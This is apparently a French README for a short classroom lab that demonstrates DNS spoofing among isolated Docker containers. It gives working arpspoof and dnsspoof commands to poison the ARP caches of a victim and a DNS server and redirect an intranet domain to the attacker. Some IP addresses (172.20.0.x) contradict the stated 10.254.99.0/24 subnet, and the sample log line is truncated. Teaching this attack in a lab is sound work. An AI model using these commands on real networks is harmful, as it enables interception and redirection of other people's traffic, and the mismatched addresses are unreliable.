## TP - DNS Spoofing

TP rapide (5-10min) présentant un exemple d'attaque de DNS Spoofing via des conteneurs Docker.

### Architecture du laboratoire

Le fichier `docker-compose.yml` déploie trois conteneurs isolés sur le sous-réseau virtuel `10.254.99.0/24` :

| Rôle            | Conteneur      | Adresse IP     | Description                                                     |
| :-------------- | :------------- | :------------- | :-------------------------------------------------------------- |
| **Victime**     | `victime`      | `10.254.99.10` | Poste client configuré pour interroger `172.20.0.53`            |
| **Serveur DNS** | `dns_legitime` | `10.254.99.53` | Résolveur DNS légitime du réseau local                          |
| **Attaquant**   | `attaquant`    | `10.254.99.66` | Machine Kali Linux équipée de `dsniff` (`arpspoof`, `dnsspoof`) |

---

### Prérequis :

- **Docker** et **Docker Compose** installés et fonctionnels.
- **Git** pour cloner ce dépôt.

---

### Déroulé du TP :

#### 1. Cloner le dépôt et démarrer le labo :

Ouvrez un terminal sur votre machine hôte et lancez l'environnement isolé :

```bash
git clone https://github.com/Sinfixx/Project-DNS-Spoofing.git
cd Project-DNS-Spoofing
docker compose up -d
```

Accédez ensuite au shell de la machine attaquant :

```bash
docker exec -it attaquant bash
```

#### 2. Préparer les outils et la fausse entrée DNS :

Créez le fichier d'association qui redirigera le domaine interne intranet.ecole.local vers l'IP de l'attaquant (172.20.0.66) :

```bash
echo "10.254.99.66 intranet.ecole.local" > /tmp/faux_dns.txt
```

Vérification :

```bash
cat /tmp/faux_dns.txt
```

doit retourner 10.254.99.66 intranet.ecole.local

#### 3. Lancer l'attaque Man-in-the-Middle & DNS Spoofing.

Empoisonner les caches ARP en arrière-plan pour placer attaquant entre victime (.10) et dns_legitime (.53)

```bash
arpspoof -i eth0 -t 10.254.99.10 10.254.99.53 >/dev/null 2>&1 &
arpspoof -i eth0 -t 10.254.99.53 10.254.99.10 >/dev/null 2>&1 &
```

Démarrer l'usurpation DNS en écoutant les requêtes UDP sur le port 53

```bash
dnsspoof -i eth0 -f /tmp/faux_dns.txt
```

Le terminal affiche dnsspoof: listening on eth0 [udp dst port 53 and not src 10.254.99.66]. Laissez ce terminal ouvert.

#### 4. Vérifier l'impact côté victime :

Ouvrez un second terminal sur votre machine hôte et simulez une requête de résolution de nom depuis la machine victime :

```bash
docker exec -it victime nslookup -type=A intranet.ecole.local
```

Note : Attendez 2 à 3 secondes après avoir lancé dnsspoof avant d'exécuter la commande côté victime, le temps que les premières trames arpspoof (émises toutes les 2 secondes) empoisonnent les caches ARP des deux machines. Si la première requête échoue, relancez-la immédiatement.

Résultats attendus :

- Côté victime : La résolution renvoie :
  Non-authoritative answer:
  Name: intranet.ecole.local
  Address: 10.254.99.66

- Côté attaquant : dnsspoof affiche une ligne de log indiquant qu'une fausse réponse DNS a été envoyée à 10.254.99.10. exemple:

  0.254.99.10.47852 > 10.254.99.53.53: 16588+ A? intranet.ecole.local

Si le résultat n'est pas le bon, envoyé la dernière commande une seconde fois

#### Nettoyage :

Une fois le TP terminé, fermez les terminaux des conteneurs (exit) et supprimez l'infrastructure virtuelle depuis la machine hôte

```bash
docker compose down
```
